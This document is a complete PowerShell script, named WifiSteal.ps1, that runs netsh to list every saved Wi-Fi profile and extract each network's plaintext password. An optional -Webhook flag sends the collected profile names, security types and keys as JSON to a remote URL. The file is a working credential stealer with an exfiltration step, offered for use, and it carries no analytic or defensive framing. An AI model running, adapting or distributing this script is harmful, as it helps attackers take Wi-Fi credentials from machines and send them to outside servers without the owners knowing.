# Flags: -Show, -Webhook -Help
[CmdletBinding()]
param(
    [switch]$Show,
    [string]$Webhook,
    [switch]$Help
)

# Help message
if ($Help -or $PSBoundParameters.Count -eq 0) {
    Write-Host "Usage: .\WifiSteal.ps1 [-Show] [-Webhook <url>] [-Help]"
    Write-Host ""
    Write-Host "Options:"
    Write-Host "  -Show       Display the results in the console."
    Write-Host "  -Webhook    Send the results to a specified webhook URL."
    Write-Host "  -Help       Show this help message."
    return
}

# Set the output encoding to UTF-8
[Console]::OutputEncoding = [Text.Encoding]::UTF8

$profiles = netsh.exe wlan show profiles |
    Select-String '^\s+[^:]+:\s(.+)$' |
    ForEach-Object { $_.Matches[0].Groups[1].Value }

$results = foreach ($profil in $profiles) {
    $details = netsh.exe wlan show profile name="$profil" key=clear

    $security = $details |
        Select-String '^\s+(Authentification|Authentication)\s+:\s(.+)$' |
        ForEach-Object { $_.Matches[0].Groups[2].Value.Trim() } |
        Select-Object -Unique

    $key = $details |
        Select-String '^\s+(Contenu de la clé|Key Content)\s+:\s(.+)$' |
        ForEach-Object { $_.Matches[0].Groups[2].Value }

    [pscustomobject]@{
        Profile   = $profil
        Security = $security -join ', '
        Key      = $key
        Length = $key.Length
    }
}

if ($Show) {
    $results | Select-Object Profile, Security, Length, Key | Format-Table -AutoSize -Wrap
}

if ($Webhook) {
    $body = @{ results = $results } | ConvertTo-Json
    $null = Invoke-RestMethod -Uri $Webhook -Body $body -ContentType 'application/json' -Method POST
}
